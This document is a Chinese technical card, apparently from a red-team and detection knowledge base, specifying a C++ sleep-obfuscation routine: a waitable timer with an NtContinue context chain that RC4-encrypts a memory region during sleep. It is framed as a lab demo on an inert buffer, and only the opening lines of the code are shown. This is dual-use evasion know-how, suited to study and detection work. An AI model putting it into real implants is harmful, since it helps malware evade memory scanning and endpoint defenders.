# CreateWaitableTimerEx + SetWaitableTimer + NtContinue 睡眠混淆（R-C2X-218）
语言/运行时：C++17（MSVC x64；仅当前自有进程） ｜ 平台与架构：Windows 10/11 x64（AMD64，不含 WOW64/ARM64；`CREATE_WAITABLE_TIMER_HIGH_RESOLUTION` 需 Windows 10 1803 build 17134+） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）、`ntdll.dll!NtContinue` 与 `advapi32.dll!SystemFunction032`（运行时解析，不链接 `ntdll.lib`/`advapi32.lib`） ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；普通用户权限即可，无需跨进程权限；CET `UserShadowStack` 未强制启用；目标区为本进程 `VirtualAlloc` 的 `MEM_PRIVATE` `PAGE_EXECUTE_READ` 页 ｜ 动作：`CreateWaitableTimerExW(NULL, NULL, CREATE_WAITABLE_TIMER_HIGH_RESOLUTION, TIMER_ALL_ACCESS)` → 构造 ROP CONTEXT 链：`VirtualProtect(载荷, PAGE_READWRITE)` → `SystemFunction032` 加密 → `SetWaitableTimer(hTimer, &dueTime(-<SLEEP_MS>*10000), 0, NULL, NULL, FALSE)` → `WaitForSingleObject(hTimer, INFINITE)` → `SystemFunction032` 解密 → `VirtualProtect` 还原 `PAGE_EXECUTE_READ` → `NtContinue(&savedCtx, FALSE)`；以 `NtContinue(&ropCtx[0], FALSE)` 启动链并在恢复后校验与清理 ｜ 占位符：`<SLEEP_MS>`、`<RC4_KEY>`、`<TIMER_FLAGS>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-218 的完整可编译 C++17 单文件实现，源文件保存为 `timer_ntcontinue_sleep.cpp`（UTF-8 无 BOM）。它面向防守方与学习者，在**已授权的隔离靶场自有进程**内演示「高分辨率可等待计时器 + `SetWaitableTimer` 相对到期 + `NtContinue` 上下文链」的睡眠混淆状态机：先以 `CreateWaitableTimerExW(NULL, NULL, CREATE_WAITABLE_TIMER_HIGH_RESOLUTION, TIMER_ALL_ACCESS)` 创建匿名高分辨率可等待计时器，再构造一份真实捕获的 `savedCtx` 与 7 份链上下文 `ropCtx[0..6]`，依次执行 `VirtualProtect(载荷, PAGE_READWRITE)`、`SystemFunction032` RC4 加密、`SetWaitableTimer`（负值 100 ns 相对到期、`lPeriod=0`、完成例程 `NULL`、`fResume=FALSE`）、`WaitForSingleObject(hTimer, INFINITE)`、`SystemFunction032` 解密、`VirtualProtect` 还原 `PAGE_EXECUTE_READ`，最后经链尾节点执行 `NtContinue(&savedCtx, FALSE)` 回到原工作线程捕获点正常返回。

被加密对象只是程序用 `VirtualAlloc` 自行分配的一块 `MEM_PRIVATE` 惰性测试缓冲：起始写入 `MZ` 两字节标记和确定性文本图样，**从不作为代码执行、不加载模块、不访问网络、不写注册表或服务、不跨进程操作**，也不加密当前 EXE 映像、系统 DLL 或线程栈。默认页基线为 `PAGE_EXECUTE_READ`（`0x20`），链内降为 `PAGE_READWRITE`（`0x04`）并在加密期停留，唤醒后恢复 `PAGE_EXECUTE_READ` 并核对每页保护与 FNV-1a 摘要；主线程在睡眠窗口内每 50 ms 只读采样一次页保护与香农熵（属本程序教学自观测，不是 EDR 遥测）。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制与观测依据库内 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/机制与源码拆解.md) 第 1.2、1.6、2、3、5.1 节、[检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md) 第 1–6 节、[Cronos 逐段注释](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/拆解注释/Cronos-CronosSleep逐段注释.md) 与 [来源说明](../../../../参考资料/来源说明/红队与对抗/睡眠混淆与内存加密.md)。本卡为静态撰写与库内文档核对，**未编译、未在 Windows 上运行、未采集任何 ETW/Sysmon/内存扫描事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`CreateWaitableTimerExW` 四个参数的位置与 `<TIMER_FLAGS>` 语义**。原型为 `CreateWaitableTimerExW(lpTimerAttributes, lpTimerName, dwFlags, dwDesiredAccess)`：第 1 个 `NULL` 是安全属性（默认 DACL、句柄不可继承），第 2 个 `NULL` 是计时器名（**匿名对象**，不进 `\BaseNamedObjects` 或会话命名空间，不会留下 Cronos 五个命名计时器那样的对象名特征），第 3 个参数才是 `dwFlags`（`<TIMER_FLAGS>`），第 4 个是 `dwDesiredAccess`（清单固定 `TIMER_ALL_ACCESS`，`0x1F0003`）。`dwFlags` 只接受两个公开位的组合：`CREATE_WAITABLE_TIMER_MANUAL_RESET = 0x1` 与 `CREATE_WAITABLE_TIMER_HIGH_RESOLUTION = 0x2`，故 `<TIMER_FLAGS>` 合法值为 `0`（普通同步计时器对照）、`1`（手动重置普通计时器）、`2`（高分辨率同步计时器，清单默认）与 `3`（高分辨率手动重置计时器），其余位一律按 `E_ARG` 退出 1。`TIMER_ALL_ACCESS` 包含 `TIMER_MODIFY_STATE`（`0x2`，`SetWaitableTimer` 必需）与 `SYNCHRONIZE`（`0x100000`，句柄等待必需），句柄权限足够；若自行缩小 `dwDesiredAccess` 为只有 `TIMER_QUERY_STATE` 的权限，`SetWaitableTimer` 会失败。
2. **`HIGH_RESOLUTION` 的版本门槛与 `ERROR_INVALID_PARAMETER`**。`CREATE_WAITABLE_TIMER_HIGH_RESOLUTION` 从 Windows 10 版本 1803（build 17134，2018 年 4 月更新）与对应 Windows Server 版本起提供；在不支持的系统版本或传入未识别的 `dwFlags` 位时，`CreateWaitableTimerExW` 返回 `NULL` 且 `GetLastError()` 为 `ERROR_INVALID_PARAMETER`（`87`）。本卡在失败分支按标志与错误码区分：带 `0x2` 且错误为 `ERROR_INVALID_PARAMETER` 时返回退出码 3（`E_VERSION`，系统/标志版本不支持），不带 `0x2` 的 `ERROR_INVALID_PARAMETER` 归退出码 1（`E_ARG`），`ERROR_ACCESS_DENIED` 归退出码 4（`E_PERM`）。高分辨率只改善内核计时器到期粒度（减少默认时钟周期约 15.6 ms 或动态时钟合并带来的偏差），不是硬实时保证：硬件时钟精度、计时器合并与系统调度负载仍会推迟实际唤醒时间。
3. **相对到期时间必须为负、单位为 100 ns**。`SetWaitableTimer` 的 `lpDueTime` 使用 `LARGE_INTEGER`（与 `FILETIME` 相同的 64 位整数，1 单位 = 100 ns = `0.1 µs`）：**正值**表示自 `1601-01-01 00:00:00 UTC` 起的绝对时间，**负值**表示相对调用时刻的间隔。本卡按清单写 `due.QuadPart = -static_cast<LONGLONG>(sleepMs) * 10000LL`，并在入链前断言 `< 0`。典型写错方式与后果：
   - 漏掉负号（`+sleepMs*10000`）：被解释为 1601 年附近的绝对时刻，立即到期，睡眠窗口趋近 0，进程看起来“链跑通了但根本没睡”；
   - 乘成 `1000`（微秒换算）：实际等待只有预期的 `1/10`（如 2000 ms 变 200 ms），采样器容易错过加密窗口；
   - 直接传 `-sleepMs`（未换算 100 ns）：实际只等 `sleepMs × 0.1 µs`，比预期短 10000 倍；
   - 单位换算写错导致时间异常拉长：超过主线程超时预算后触发救援（主线程重新以 50 ms 相对到期武装同一计时器放行链，仍失败才终止自建工作线程），程序报 `E_TIMEOUT` 退出 2，不把超时当成功。
   `lPeriod=0` 表示单次触发不周期重启；Windows 8 及以后相对到期**不计入**机器处于低功耗睡眠的时间（见库内 [SetWaitableTimer 原文](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/synchapi/nf-synchapi-setwaitabletimer.md) 第 77–83 行）。
4. **完成例程为 `NULL` 时走“句柄信号态”而非 APC**。清单在 `SetWaitableTimer` 第 4、5 个参数传 `NULL, NULL`，因此**没有** `pfnCompletionRoutine`，不会向线程 APC 队列投递定时器回调。定时器到期只做一件事：把内核计时器对象状态置为信号态，唤醒阻塞在该句柄上的 `WaitForSingleObject(hTimer, INFINITE)`。这与 Cronos 把 `NtContinue` 作为完成例程并配 `SleepEx(INFINITE, TRUE)` 可警告等待完全不同：库内 [Using Waitable Timers with an APC](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/using-a-waitable-timer-with-an-asynchronous-procedure-call.md) 第 21 行专门警告“使用 APC 完成例程时不应直接等定时器句柄，否则会因句柄信号态提前退出可警告状态而错过 APC”；本卡恰好**不依赖 APC**，所以直接等句柄是正确设计。`WaitForSingleObject` 是非可警告等待，期间到达的普通用户态 APC 不会被该等待点派发。`fResume=FALSE` 表示计时器到期不尝试把系统从休眠唤醒；若改成 `TRUE` 且系统不支持唤醒，`SetWaitableTimer` 仍可能返回成功但把 `GetLastError()` 留为 `ERROR_NOT_SUPPORTED`（库内 `SetWaitableTimer` 原文第 102 行），故代码只以返回的 `BOOL` 判成败。
5. **同步计时器/手动重置差异与句柄存活边界**。清单调用不传 `CREATE_WAITABLE_TIMER_MANUAL_RESET`（`dwFlags=2`）时创建的是**同步计时器**（synchronization timer）：进入信号态后一直保持，直到某个线程完成一次等待操作即被消耗（见 [Waitable Timer Objects](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/waitable-timer-objects.md) 第 17–18、33 行）。本卡每轮只武装一次、等待一次，单轮内同步与手动重置（`<TIMER_FLAGS>` 加 `1`）结果一致；若多轮复用，手动重置计时器信号态不会自动清除，必须靠下一次 `SetWaitableTimer` 重设。`CancelWaitableTimer` 只把计时器移出内核计时器队列，**不会把已置位的信号态改回未信号，也不会唤醒已阻塞在等待函数里的线程**（原文第 40–42 行）。
   **句柄必须在等待前和等待期间保持有效**：若 `hTimer` 或完成/通知事件句柄在等待前已关闭，或等待途中被另一线程 `CloseHandle`，`WaitForSingleObject` 会返回 `WAIT_FAILED`（`0xFFFFFFFF`）且 `GetLastError()=ERROR_INVALID_HANDLE`（`6`），此后该句柄值还可能被新对象复用；最后句柄关闭会销毁内核计时器对象（[CreateWaitableTimerW 原文](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/synchapi/nf-synchapi-createwaitabletimerw.md) 第 118 行）。本卡所有句柄统一放在 `LabSession` 中持有到链工作线程退出后再关闭，入链前还用 `GetHandleInformation` 预检；超时救援也坚持“先让工作线程退出，再关句柄和释放内存”的顺序。
6. **ROP `CONTEXT` 链的捕获、`Rsp` 对齐与独立链栈**。`NtContinue(PCONTEXT Context, BOOLEAN TestAlert)` 用 `Context` 整体替换当前线程的 `Rip`、`Rsp`、通用寄存器与标志位（`TestAlert=FALSE` 不在恢复后测试 APC 队列）。若 `Rip` 指向函数入口、`Rcx..R9`（及栈参数）准备好、`Rsp` 指向 `[Rsp]=返回地址` 的可写栈槽，线程恢复执行时就像被“调用”到该函数，函数执行 `ret` 时弹出 `[Rsp]`。
   本卡在工作线程内调用 `ntdll!RtlCaptureContext(&savedCtx)` 取得真实上下文，要求 `Rsp % 16 == 8`（x64 Microsoft ABI 被调用方入口对齐约定），并给 7 份 `ropCtx` 各自分配一块 8 KiB 的私有链栈槽位（共 64 KiB 独立 `VirtualAlloc` `MEM_PRIVATE` 区域，与 `savedCtx` 所在的线程 TIB 栈完全分离）。这样链执行期间线程的真实栈帧未被覆盖，链尾 `NtContinue(&savedCtx, FALSE)` 能精确把 `Rsp` 切回 `RunContextChainOnWorker` 内 `RtlCaptureContext` 之后的位置；代码用 `volatile`/`Interlocked` 原子变量 `chainPhase` 区分“首次出发”（构建并 `NtContinue(&ropCtx[0], FALSE)`）和“从链尾恢复到达”（置 `resumedSavedCtx=1` 后正常 `return` 回 `ChainWorkerProc`）。链中各步的 `Rsp` 落在独立于 TIB 的私有栈块上，正是清单要求的“`NtContinue` 从非映像栈/异常栈恢复上下文”观测面。
7. **为什么每步用带返回值检查的包装器，而不是裸把 `Rip` 填成 API 地址后无条件下冲**。清单给出逻辑调用链顺序。若把 `Rip` 直接填 `VirtualProtect` 且不加失败判断，一旦 `VirtualProtect(PAGE_READWRITE)` 因 ACG（禁止动态代码）、页属性异常或权限被拒而失败，载荷页仍是 `PAGE_EXECUTE_READ`（不可写），紧接着裸执行 `SystemFunction032` 往 RX 页写密文就会触发访问冲突（`0xC0000005`），此时线程还在伪造栈上，极难恢复。本卡每份 `ropCtx[i].Rip` 指向 EXE `.text`（`MEM_IMAGE`、排除区）内的 `NOINLINE` 包装器，包装器内部按清单**精确参数**调用真实 API（如 `SetWaitableTimer` 完整 6 参数 `hTimer, &dueTime, 0, NULL, NULL, FALSE`），先核对 `BOOL`/`NTSTATUS`/`WAIT_OBJECT_0` 与 `oldProtect` 结果，成功才通过 `ChainJump` 调用 `NtContinue(&ropCtx[i+1], FALSE)`；任一步失败立即记录步号与错误码，直接执行 `NtContinue(&savedCtx, FALSE)` 短路回原线程栈做兜底解密与恢复保护。链尾 `ropCtx[6]` 对应清单的 `NtContinue(&savedCtx, FALSE)` 节点，由 `StepFinalResume` 调用 `ChainJump(&s->savedCtx)` 实现，以便 `NtContinue` 万一返回非 0 `NTSTATUS` 时仍能记录错误并退出工作线程，而不是盲目 `ret` 崩溃。
8. **`SystemFunction032` 的 16 字节描述结构、参数顺序与 RC4 对称性**。`SystemFunction032` 是 `advapi32.dll` 导出、未在公开 Win32 SDK 头文件中声明的 RC4 加解密函数，原型按 `LONG NTAPI fn(USTRING32* Data, USTRING32* Key)` 声明；描述结构在 x64 下为 `{ DWORD Length; DWORD MaximumLength; PVOID Buffer; }`（偏移 `0/4/8`，`sizeof=16`），与库内 Cronos `CRYPT_BUFFER` 完全一致（见 [Cronos.h](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/Cronos/headers/Cronos.h) 第 16–24 行）。参数顺序是**第一个参数为数据、第二个参数为密钥**（`Rcx=&Data`、`Rdx=&Key`）：[机制与源码拆解](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/机制与源码拆解.md) 第 5.1 节专门指出上游 Ekko 源码注释把两者写反、实际寄存器赋值才是对的。RC4 是流密码：每次调用都从密钥重新初始化内部 S 盒，不设填充，因此同一 `(Data, Key)` 连续调两次即还原，但两次之间**数据区不能被其他代码改写、密钥描述符与密钥字节不能被改动**。`Data.Length` 与 `MaximumLength` 均设为载荷长度，`Key.Length` 与 `MaximumLength` 均设为 `16`；`<RC4_KEY>` 解析后存入未加密的全局 `LabSession.keyBytes`，它必须在加密期明文可读，这意味着内存取证/转储可在睡眠期读到 16 字节密钥——本卡日志只打印 `key_len=16`，从不打印密钥内容，结束时用 `SecureZeroMemory` 清零。
9. **排除区与载荷页属性一致性**。`VirtualProtect` 按页粒度生效，只要范围中任一页未提交都会失败且不修改任何页（[VirtualProtect 原文](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/memoryapi/nf-memoryapi-virtualprotect.md) 第 76、100 行）。本卡载荷来自单次独立的 `VirtualAlloc(..., MEM_RESERVE|MEM_COMMIT, PAGE_READWRITE)`，预填图样后用 `VirtualProtect` 切到清单基线 `PAGE_EXECUTE_READ`；入链前逐页 `VirtualQuery` 核对 `MEM_COMMIT` + `MEM_PRIVATE` + `PAGE_EXECUTE_READ` 与页对齐，并显式排除：当前链工作线程栈（`GetCurrentThreadStackLimits`）、64 KiB 私有链栈、`LabSession`（含 `savedCtx`/`ropCtx`/密钥/描述符/句柄）、本 EXE 映像以及 `ntdll.dll`/`kernelbase.dll`/`advapi32.dll` 映像，任一重叠即退出 3（`E_VERIFY`），不调用 `VirtualProtect`。链启动前还会把 `PAGE_EXECUTE_READ` 保存为 `baselineProtect`，链内第 6 步按清单写死恢复 `PAGE_EXECUTE_READ`，主线程恢复后同时验证 `oldProt1==0x20`、`oldProt2==0x04` 与当前每页保护。解密还原 RX 后调用 `FlushInstructionCache` 保证指令缓存一致。
10. **CET、CFG 与普通 SEH 的边界**。启动正式链前通过 `GetProcessMitigationPolicy(..., ProcessUserShadowStackPolicy, ...)` 读取 `PROCESS_MITIGATION_USER_SHADOW_STACK_POLICY.Flags`：若 `EnableUserShadowStack`（位 `0`，`flags & 1`）置位，说明 CPU 与进程开启了硬件用户影子栈，`NtContinue` 强行改写 `Rip`/`Rsp` 使普通栈返回地址与硬件影子栈不一致时会产生控制保护异常（`#CP`）乃至快速失败（常见为 `0xC0000409`），普通 C++ `catch`/`/EHa` 无法可靠拦截和回滚。因此本卡在未开影子栈的靶机外**直接以退出码 3（`E_VERIFY`）拒绝启动正式链**；`--selftest` 仅报告该状态不执行链。若未检测到强制影子栈但 `NtContinue` 本身返回非 0 `NTSTATUS`（例如参数/上下文标志校验失败），`ChainJump` 记录 `lastNtStatus`、置完成事件并调用 `ExitThread(2)` 只结束本程序自建的链工作线程，主线程随后完成解密与保护恢复并退出 3（`E_VERIFY`）。若发生内核级快速失败或不可恢复硬件异常导致进程直接终止，操作系统会随进程结束回收句柄与虚拟地址空间，隔离虚拟机层面的回滚仍依赖测试前快照。本卡不使用进程内 inline hook、不关闭 CFG/CET 策略、不跨进程操作。

## 配置、占位符与日志

只列本卡用到的占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>` 来自 D02 第 2.4 节；`<SLEEP_MS>`、`<RC4_KEY>`、`<TIMER_FLAGS>` 来自 R-C2X-218 清单行，属本卡专有运行时占位符，按 D02 命名与四层注入规则在卡内声明（跨卡复用前宜登记到 D02 第 2 节并同步术语表），不把对应值硬编码进源码业务逻辑（源码只保留 `#ifndef` 编译期默认宏）。尖括号占位符只出现在卡头与说明文字，不写进 C++ 标识符；`<RC4_KEY>` 在这里是 16 字节测试密钥字符串占位符（不是 `<AUTH_TOKEN>` 认证令牌），禁止填入真实凭据或外部生产密钥。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<SLEEP_MS>`（清单卡级） | uint32，默认 `2000`；范围 `50–300000` | `sleep_ms` | `CSKF_SLEEP_MS` | `CSKF_SLEEP_MS_DEFAULT`（数字宏不加引号） | `--sleep-ms` | 相对到期毫秒数；内部换算为 `LARGE_INTEGER.QuadPart = -<SLEEP_MS> * 10000`（100 ns 单位负值），传给 `SetWaitableTimer`；过小不利于采样观测，过大延长靶场等待 |
| `<RC4_KEY>`（清单卡级） | string，默认 `cskf-lab-key0001`；**恰好 16 字节**且每字节为可打印 ASCII（`0x21–0x7E`） | `rc4_key` | `CSKF_RC4_KEY`（推荐注入方式） | `CSKF_RC4_KEY_DEFAULT`（字符串宏） | `--rc4-key`（命令行可能出现在进程命令行审计中，慎用于自定义值） | 运行时填入 `UString32{Length=16, MaximumLength=16, Buffer=keyBytes}` 供两次 `SystemFunction032` 使用；只用于本卡惰性测试图样，禁止写真实密钥，日志只记长度 |
| `<TIMER_FLAGS>`（清单卡级） | uint32，默认 `2`；仅允许 `0/1/2/3` | `timer_flags` | `CSKF_TIMER_FLAGS` | `CSKF_TIMER_FLAGS_DEFAULT`（数字宏不加引号） | `--timer-flags` | 原样作为 `CreateWaitableTimerExW` 第 3 参 `dwFlags`：`2`=`CREATE_WAITABLE_TIMER_HIGH_RESOLUTION`，`1`=`CREATE_WAITABLE_TIMER_MANUAL_RESET`，`3`=两者相加，`0`=普通计时器对照；含 `0x2` 需 Windows 10 1803+ |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；长度 ≤260 字符；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层为对象、拒绝重复键与尾随内容；默认路径不存在时跳过文件层并记 WARN |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有命令行开关（不扩展占位符表）：`--selftest`（只读自检：只做四层配置合并与校验、查询 OS build 与 CET 策略、核对相对到期换算，输出 `stdout` 摘要；**不分配/改保护载荷页、不创建计时器/事件/线程、不调用 `SetWaitableTimer`/`NtContinue`/`SystemFunction032`**）、`--payload-size <bytes>`（自分配测试缓冲长度，`4096–1048576` 且为 `4096` 倍数，默认 `16384`）、`--help`（打印用法退出 0）。

合并顺序与错误分类遵循 D02 第 3.2、6.1 节：命令行 > `CSKF_*` 环境变量（非空才覆盖）> JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 指向的文件不存在/不可读退出 1（`E_ARG`，权限拒绝退出 4 `E_PERM`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB 或尾随内容退出 3（`E_JSON`）；JSON 字段类型不符（如 `sleep_ms` 写成字符串或小数、`rc4_key` 写成数字）退出 3（`E_VERIFY`）；环境变量/命令行/JSON 数字越界、`log_level` 非枚举、`rc4_key` 非 16 个可打印 ASCII 退出 1（`E_ARG`）；未知字段忽略并以 `WARN` 记一次字段名（不打印字段值）。

隔离靶场 `cskf.json` 示例（只含本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验）：

```json
{
  "sleep_ms": 2000,
  "rc4_key": "cskf-lab-key0001",
  "timer_flags": 2,
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`rc4_key` 为公开写明的 16 字节测试向量而非真实凭据，若临时改成自生成测试值则该文件不得提交入库、用后删除；不含真实主机地址、域名与令牌。
检测/噪声：读取配置文件只产生本进程文件读取（若主机审计开启可对应 Sysmon 11/文件审核读事件，常规默认配置下噪声极低）；`config.loaded` 只记级别、睡眠毫秒、标志位、密钥长度和载荷大小，不打印配置原文与密钥。

`stderr` 日志按 D02 第 4 节输出 UTF-8 JSON Lines，不新增固定字段：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `timerntsleep`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名（严格限于代码实际发出的名称）：`config.default_missing`、`config.unknown`、`config.loaded`、`mitigation.checked`、`timer.created`、`payload.prepared`、`chain.started`、`window.observed`、`verify.ok`、`chain.ok`、`selftest.ok`、`rescue.rearm`、`rescue.terminate`、`recovery.forced`、`fatal`。所有事件均不打印内存绝对地址、密钥字节、密文/明文字节内容或 CONTEXT 内容。

一条虚构的成功流程日志示例（时间戳与耗时均为示意值，**不是实测输出**）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"timerntsleep","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO sleep_ms=2000 timer_flags=2 key_len=16 payload_size=16384 json_loaded=true"}
{"ts":"2026-12-23T08:00:00.110Z","level":"INFO","component":"timerntsleep","event":"mitigation.checked","session_id":"","task_id":"","rc":0,"msg":"precheck: os_build=22621 shadow_stack_flags=0"}
{"ts":"2026-12-23T08:00:00.112Z","level":"INFO","component":"timerntsleep","event":"timer.created","session_id":"","task_id":"","rc":0,"msg":"anonymous waitable timer created: timer_flags=2 access=TIMER_ALL_ACCESS"}
{"ts":"2026-12-23T08:00:00.115Z","level":"INFO","component":"timerntsleep","event":"chain.started","session_id":"","task_id":"","rc":0,"msg":"worker thread resumed; NtContinue chain launched with due_100ns negative relative"}
{"ts":"2026-12-23T08:00:00.205Z","level":"INFO","component":"timerntsleep","event":"window.observed","session_id":"","task_id":"","rc":0,"msg":"sampled encrypted RW window: Protect=0x04 high_entropy=7.93 bit/byte","bytes":16384}
{"ts":"2026-12-23T08:00:02.118Z","level":"INFO","component":"timerntsleep","event":"verify.ok","session_id":"","task_id":"","rc":0,"msg":"resumed savedCtx: decrypted hash match and Protect=0x20 per page verified","duration_ms":2103}
{"ts":"2026-12-23T08:00:02.120Z","level":"INFO","component":"timerntsleep","event":"chain.ok","session_id":"","task_id":"","rc":0,"msg":"timer, event, thread handles closed; buffers freed and key zeroed"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方按需重定向到仅当前用户可读写的临时文件，用后删除、不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 逐行校验。
检测/噪声：这些 JSONL 是本程序自产日志而非系统遥测；`window.observed` 只有在主线程采样确实看到 `encrypted && protectChanged` 且 `VirtualQuery` 保护为 `PAGE_READWRITE` 时才写出，不能拿它替代 ETW-TI 或外部内存扫描证据；`duration_ms` 是程序内部时钟差，不是高精度计时器分辨率证明。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过（只读）；`CreateWaitableTimerExW`、7 节点链、`NtContinue(&savedCtx)` 恢复、逐页 RX 恢复、FNV-1a 摘要核对与资源清理全部成功且未触发超时救援 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数、缺值或空值；`log_level` 非枚举；`sleep_ms`/`payload_size` 越界或未对齐；`timer_flags` 不在 `0..3`；`rc4_key` 非 16 个可打印 ASCII；路径为空或超 260 字符；显式 `--config`/`CSKF_CONFIG` 不存在（`E_ARG`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | 未预期 C++ 异常；非权限类的 `VirtualAlloc`/`CreateEventW`/`CreateThread`/`ResumeThread`/`CreateWaitableTimerExW` 失败；`hWorker` 等待句柄 `WAIT_FAILED`；主线程超时预算耗尽并触发计时器重武装/救援收束（`E_TIMEOUT`，确保载荷先恢复保护后退出）；工作线程在未恢复 `savedCtx` 的情况下异常结束 |
| 3 | `E_JSON` / `E_VERIFY` / `E_VERSION` | JSON 非法（BOM、非 UTF-8、语法错误、重复键、非对象、超 1 MiB、尾随内容，`E_JSON`）；字段类型非字符串或非整数（`E_VERIFY`）；CET `EnableUserShadowStack` 置位拒绝伪造 CONTEXT、`NtContinue` 返回非 0 `NTSTATUS`、句柄入链前失效或等待中 `ERROR_INVALID_HANDLE`、`SetWaitableTimer`/`SystemFunction032` 非权限失败、`VirtualProtect` 非权限失败、排除区重叠、载荷基线或摘要核验不符（`E_VERIFY`）；`HIGH_RESOLUTION` 在不支持版本返回 `ERROR_INVALID_PARAMETER` 或系统导出缺失（`E_VERSION`） |
| 4 | `E_PERM` | 配置文件读取被拒；`LoadLibraryExW` 或 `VirtualAlloc`/`VirtualProtect` 返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`；创建事件/计时器/线程返回权限拒绝（`E_PERM`） |

构建：`cl /nologo /EHa /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS timer_ntcontinue_sleep.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 本机命令提示符；Windows SDK 10.0.22621；`/EHa` 使主线程 SEH 异常也能进入 `catch(...)` 触发恢复守卫；输出 `timer_ntcontinue_sleep.exe` 与 `.obj`，编译产物不提交）。

校验：`timer_ntcontinue_sleep.exe --selftest`（只读自检，期望退出码 0、`stdout` 末行 `selftest ok: ... no_alloc_no_timer_no_thread=1`，`stderr` 可用 `2>selftest.jsonl` 重定向后执行 `jq -c . selftest.jsonl` 核对；Windows 10 1803+ 且未强制启用 CET 用户影子栈的环境才通过完整自检；本卡编写时未执行该命令）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出一段解析、一个代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序排列，按段序拼合（各块首行段标注本身也是合法的 `//` 注释，去掉或保留均不影响编译）即得可由 `构建：`/`校验：` 命令处理的单文件 `timer_ntcontinue_sleep.cpp`。全部函数位于匿名命名空间，只有 `main` 在命名空间外；每步 CONTEXT 的构造、链跳转和回滚顺序均在注释中写明意图与失败走向。

### 1. 文件头、编译期常量、导出原型与全局会话结构

本段集中给出编译开关（必须在包含 `<windows.h>` 前定义）、系统与标准库头文件、D02 四层默认宏、函数指针与 16 字节 RC4 描述结构原型，以及保存配置、句柄、函数地址、排除栈界、原子进度计数和 `CONTEXT` 的 `LabSession`。`g_session` 与指针 `g_s` 位于本 EXE 的静态存储区，天然不在惰性载荷页内，也不会因线程栈切换而失效。

```cpp
// timer_ntcontinue_sleep.cpp 第 1/12 段：文件头、编译期常量、导出原型与全局会话结构
// timer_ntcontinue_sleep.cpp — R-C2X-218 CreateWaitableTimerEx + SetWaitableTimer + NtContinue 睡眠混淆
// 用途：仅在自有隔离靶场进程内演示「RX→RW→RC4 加密→高分辨率计时器等待→RC4 解密→恢复 RX→NtContinue 回原上下文」。
// 边界：载荷区为自分配惰性测试字节，从不执行；不跨进程、不联网、不写注册表/服务、不关闭 CET/CFG/EDR。
// 配置：命令行 > CSKF_* 环境变量 > JSON 配置 > 编译期默认宏（D02）；日志输出到 stderr（JSON Lines）。
// 依赖：MSVC 19.3x x64、Windows SDK 10.0.22621、kernel32.lib；NtContinue/SystemFunction032 运行时解析。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：CreateWaitableTimerExW/HIGH_RESOLUTION 声明需要
#endif
#ifndef _WIN64
#error "R-C2X-218 requires MSVC x64: CONTEXT/Rsp layout and 16-byte UString32 are x64 specific."
#endif
